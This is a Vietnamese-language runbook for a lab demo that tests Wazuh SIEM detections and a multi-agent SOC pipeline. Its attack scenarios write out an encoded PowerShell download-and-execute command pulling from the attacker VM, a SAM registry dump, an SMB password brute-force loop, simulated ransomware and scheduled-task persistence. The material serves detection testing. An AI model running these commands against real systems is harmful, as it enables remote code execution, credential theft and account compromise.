# Runbook Triển Khai Demo VMware + Wazuh (`192.168.65.161`) → `TLCN_MULTI_AGENT`

## 1. Bảng Quy Hoạch IP & Topo Thực Tế

Lab 4 máy chạy chung dải mạng ảo `192.168.65.0/24` (VMware NAT, mạng phẳng — không router).

| Thiết bị | Vai trò | IP | Ghi chú |
|---|---|---|---|
| **Host (`TLCN_MULTI_AGENT`)** | SOC Console | `192.168.65.1` | Webhook `:8000`, Dashboard `:8501` (Streamlit) |
| **Wazuh Manager VM** | SIEM Server | `192.168.65.161` | Mở cổng `1514` (agent), `1515` (đăng ký), `443` |
| **Win10 (Victim)** | Endpoint bị tấn công | `192.168.65.162` | Wazuh Agent `4.14.9` + Sysmon + FIM `C:\Demo_Data` |
| **Kali (Attacker)** | Máy tấn công | `192.168.65.<IP_KALI>` | ⚠️ Điền IP thật của máy Kali |

Luồng dữ liệu: `Kali → Win10` (tấn công) → `Win10` gửi log → `Wazuh (192.168.65.161)` → webhook → `Host (192.168.65.1:8000)` → SOC Agents + Dashboard.

> ⚠️ Thay `192.168.65.<IP_KALI>` bằng IP thật của máy Kali ở mọi chỗ trong file này.

---

## 2. Giai đoạn 2 — Kiểm tra & cấu hình mạng

### 2.1 Trên `Win10` (PowerShell Run as Administrator)
```powershell
ipconfig   # xác nhận IPv4 = 192.168.65.162

# Nếu cần đặt tĩnh (đổi "Ethernet" theo kết quả Get-NetAdapter):
New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.65.162 -PrefixLength 24 -DefaultGateway 192.168.65.2
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8

# Mở SMB/WinRM/ICMP cho demo brute-force & kiểm tra kết nối
Enable-NetFirewallRule -DisplayGroup "File and Printer Sharing"
Enable-PSRemoting -Force
```

### 2.2 Trên `Kali` (Attacker)
```bash
ip a   # xác nhận IP thuộc 192.168.65.0/24

# Payload HTTP C2 vô hại cho Kịch bản 1
mkdir -p /tmp/c2
echo 'Write-Output "SOC Demo Beacon OK"' > /tmp/c2/stage.ps1
```

### 2.3 Kiểm chứng (chạy trên `Win10`)
```powershell
ping 192.168.65.<IP_KALI>
ping 192.168.65.161
Test-NetConnection 192.168.65.161 -Port 1514
Test-NetConnection 192.168.65.161 -Port 1515
```

---

## 3. Giai đoạn 3 — Cài Wazuh Agent + Sysmon + FIM trên `Win10`

### 3.1 Cài Wazuh Agent (PowerShell Admin)
```powershell
Invoke-WebRequest -Uri https://packages.wazuh.com/4.x/windows/wazuh-agent-4.14.9-1.msi -OutFile $env:TEMP\wazuh-agent.msi
msiexec.exe /i $env:TEMP\wazuh-agent.msi /q WAZUH_MANAGER='192.168.65.161' WAZUH_AGENT_NAME='Win10' WAZUH_REGISTRATION_SERVER='192.168.65.161'
NET START WazuhSvc
```

### 3.2 Cài Sysmon + bật Event Log (PowerShell Admin)
```powershell
mkdir C:\Sysmon -Force | Out-Null
Invoke-WebRequest -Uri https://live.sysinternals.com/Sysmon64.exe -OutFile C:\Sysmon\Sysmon64.exe
Invoke-WebRequest -Uri https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml -OutFile C:\Sysmon\sysmonconfig.xml
C:\Sysmon\Sysmon64.exe -accepteula -i C:\Sysmon\sysmonconfig.xml

# Bật Audit Logon Failure & PowerShell Script Block Logging (Event ID 4625 & 4104)
auditpol /set /subcategory:"Logon" /success:enable /failure:enable
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f
mkdir C:\Demo_Data -Force | Out-Null
```

### 3.3 Bổ sung `C:\Program Files (x86)\ossec-agent\ossec.conf`
1. Thêm trước thẻ `</ossec_config>`:
```xml
<localfile>
  <location>Microsoft-Windows-Sysmon/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
<localfile>
  <location>Microsoft-Windows-PowerShell/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```
2. Trong block `<syscheck>` thêm `<directories realtime="yes">C:\Demo_Data</directories>` để bật **FIM realtime**.
3. Khởi động lại Agent:
```powershell
Restart-Service WazuhSvc
```

### 3.4 Xác nhận Agent `Active`
Mở Wazuh Dashboard `https://192.168.65.161` → **Agents** → thấy `Win10` ở trạng thái `Active`.

---

## 4. Giai đoạn 4 — Deploy Webhook Integration lên Wazuh (`192.168.65.161`)

Chạy từ máy **Host** (`c:\TLCN_MULTI_AGENT`):
```powershell
scp scripts/eve_demo/custom-soc-webhook.py wazuh-user@192.168.65.161:/tmp/custom-soc-webhook.py
scp scripts/eve_demo/local_rules.xml wazuh-user@192.168.65.161:/tmp/local_rules.xml
```

Trên shell **Wazuh** (`192.168.65.161`):
```bash
sudo mv /tmp/custom-soc-webhook.py /var/ossec/integrations/custom-soc-webhook.py
sudo chown root:wazuh /var/ossec/integrations/custom-soc-webhook.py
sudo chmod 750 /var/ossec/integrations/custom-soc-webhook.py

sudo cp /var/ossec/etc/rules/local_rules.xml /var/ossec/etc/rules/local_rules.xml.bak 2>/dev/null || true
sudo mv /tmp/local_rules.xml /var/ossec/etc/rules/local_rules.xml
sudo chown root:wazuh /var/ossec/etc/rules/local_rules.xml
sudo chmod 660 /var/ossec/etc/rules/local_rules.xml
```

Mở `/var/ossec/etc/ossec.conf` (`sudo nano /var/ossec/etc/ossec.conf`), thêm vào trước `</ossec_config>`:
```xml
<integration>
  <name>custom-soc-webhook.py</name>
  <hook_url>http://192.168.65.1:8000/api/v1/webhooks/wazuh</hook_url>
  <api_key>soc-demo-secret-2026</api_key>
  <level>7</level>
  <alert_format>json</alert_format>
</integration>
```
*(Ghi chú: Host SOC nhận webhook qua `/api/v1/webhooks/wazuh` hoặc `/api/v1/wazuh-alert`.)*

Kiểm tra XML rules + khởi động lại Manager:
```bash
sudo /var/ossec/bin/wazuh-analysisd -t
sudo systemctl restart wazuh-manager
```

Khởi chạy hệ thống SOC trên Host và kiểm chứng kết nối:
```powershell
# Trên Host:
cd c:\TLCN_MULTI_AGENT
.venv\Scripts\python.exe run_live_soc.py
```
```bash
# Trên Wazuh OVA (phải trả HTTP 200):
curl -i http://192.168.65.1:8000/api/v1/health
```

---

## 5. Giai đoạn 5 — Kịch bản Demo (Kali → Win10)

### 5.0 Checklist chuẩn bị 2 phút trước khi bắt đầu
1. Wazuh Agent `Win10` đang `Active` trên Dashboard `https://192.168.65.161`.
2. Trên **Kali**: giữ cửa sổ HTTP C2 đang chạy:
   ```bash
   cd /tmp/c2 && python3 -m http.server 8080
   ```
3. Trên **Host**: chạy `.venv\Scripts\python.exe run_live_soc.py` và mở sẵn 3 màn hình:
   - Dashboard: `http://127.0.0.1:8501`
   - Kênh Discord nhận Webhook Embed
   - Hộp thư Gmail nhận báo cáo HTML + `.docx` / `.md`
4. **Nhịp chạy:** Chờ **45–60 giây** giữa mỗi kịch bản để tránh cửa sổ gộp burst (`WAZUH_WEBHOOK_BURST_COALESCE_SECONDS=20` / `DEDUP=45s`) gộp 2 kịch bản thành cùng 1 sự cố.

---

### Kịch bản 1 (3 phút): Fileless PowerShell Base64 & Kết nối C2 (Kali → Win10)
- **Lệnh chạy trên `Win10` (PowerShell):**
  ```powershell
  $cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://192.168.65.<IP_KALI>:8080/stage.ps1")'
  $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
  powershell.exe -NoProfile -EncodedCommand $b64
  ```
- **Wazuh Rule:** `Rule 100101` (Level 11, `T1059.001`, `T1105`) + `Rule 100107` (`T1071.001`).
- **Điểm nhấn:** Giải mã Base64 tự động (`decoded_command`), điều tra song song **CTI + RCA** qua LangGraph, bắt IP ngoại lai `192.168.65.<IP_KALI>`, đưa **Trigger Evidence** lên đầu báo cáo, đề xuất `BLOCK_IP 192.168.65.<IP_KALI>` ở chế độ **Advisory-Only**.

### Kịch bản 2 (2.5 phút): Trích xuất Thông tin Xác thực — SAM Dump (`Win10`)
- **Lệnh chạy trên `Win10` (PowerShell Run as Administrator):**
  ```powershell
  reg save HKLM\SAM C:\Demo_Data\sam.bak /y
  ```
- **Wazuh Rule:** `Rule 100102` (Level 12, `T1003.001`, `T1003.002`).
- **Điểm nhấn:** Phân loại riêng `OS Credential Dumping (SAM/LSASS)`, CIA **Confidentiality = High**, CAPA đề xuất bật **LSA Protection (`RunAsPPL`) & Credential Guard**.

### Kịch bản 3 (2.5 phút): Mô phỏng Ransomware + FIM Realtime (`C:\Demo_Data`)
- **Lệnh chạy trên `Win10` (PowerShell — chỉ thao tác trong `C:\Demo_Data`):**
  ```powershell
  "Tai lieu tai chinh Q4 demo" | Out-File C:\Demo_Data\bao_cao_q4.txt -Encoding utf8
  Rename-Item C:\Demo_Data\bao_cao_q4.txt C:\Demo_Data\bao_cao_q4.txt.locked -Force
  "ALL FILES ENCRYPTED - DEMO ONLY" | Out-File C:\Demo_Data\README_RESTORE.txt -Encoding utf8
  ```
- **Wazuh Rule:** `Rule 100106` (Level 10, `T1486`).
- **Điểm nhấn:** Giám sát toàn vẹn tệp realtime (**Wazuh FIM**), CIA **Integrity = High**, CAPA đề xuất **Immutable Backup + Controlled Folder Access + bảo vệ VSS**.

### Kịch bản 4 (2.5 phút): Brute-Force SMB (Kali → Win10 `192.168.65.162`)
- **Lệnh chạy trên `Kali`:**
  ```bash
  for i in $(seq 1 8); do
    smbclient -L //192.168.65.162 -U Administrator%WrongPass$i >/dev/null 2>&1 || true
  done
  ```
- **Wazuh Rule:** `Rule 60122` / `60204` (`T1110`).
- **Phương án dự phòng trên `Win10`** (nếu Kali chưa có `smbclient`):
  ```powershell
  schtasks /create /tn "SOC_Demo_Updater" /tr "powershell.exe -NoP -c exit" /sc daily /f
  ```
  *(Kích hoạt `Rule 100104` — `Persistence & Scheduled Task Abuse`.)*

### Giai đoạn 5.5 (3 phút): Dashboard, SOC Copilot (PI Active Mode) & Báo cáo NIST
1. Trên Dashboard (`http://127.0.0.1:8501`):
   - Xem **Mục 1 (Kim tự tháp ngược)** với nhận định LLM & Trigger Evidence ở đầu trang.
   - Xem bảng đo độ trễ từng agent (chứng minh **CTI + RCA chạy song song**).
   - Tải báo cáo **`.docx`** / **`.md`** chuẩn 9 mục NIST SP 800-61.
2. Truy vấn **SOC Copilot (PI Active Mode)**:
   > *"Tóm tắt chuỗi tấn công từ IP 192.168.65.<IP_KALI> trên Win10, giải thích lệnh PowerShell đã giải mã và so sánh mức độ rủi ro với sự cố dump SAM gần nhất."*
3. Điểm nhấn kiến trúc:
   - **Grounding Validator (Chống bịa đặt):** kiểm tra IP, mã MITRE so với bằng chứng thật trong `IncidentState`.
   - **4-Tier Anti-Rate-Limit LLM Router:** DeepSeek (`deepseek-v4-pro`) → Secondary Cloud → Local Ollama (`qwen2.5:1.5b`) → Deterministic-CoT.

---

## 6. Dọn Dẹp Nhanh Sau Demo (30 giây)

Trên `Win10` (PowerShell):
```powershell
Remove-Item C:\Demo_Data\sam.bak, C:\Demo_Data\bao_cao_q4.txt.locked, C:\Demo_Data\README_RESTORE.txt -Force -ErrorAction SilentlyContinue
schtasks /delete /tn "SOC_Demo_Updater" /f 2>$null
```

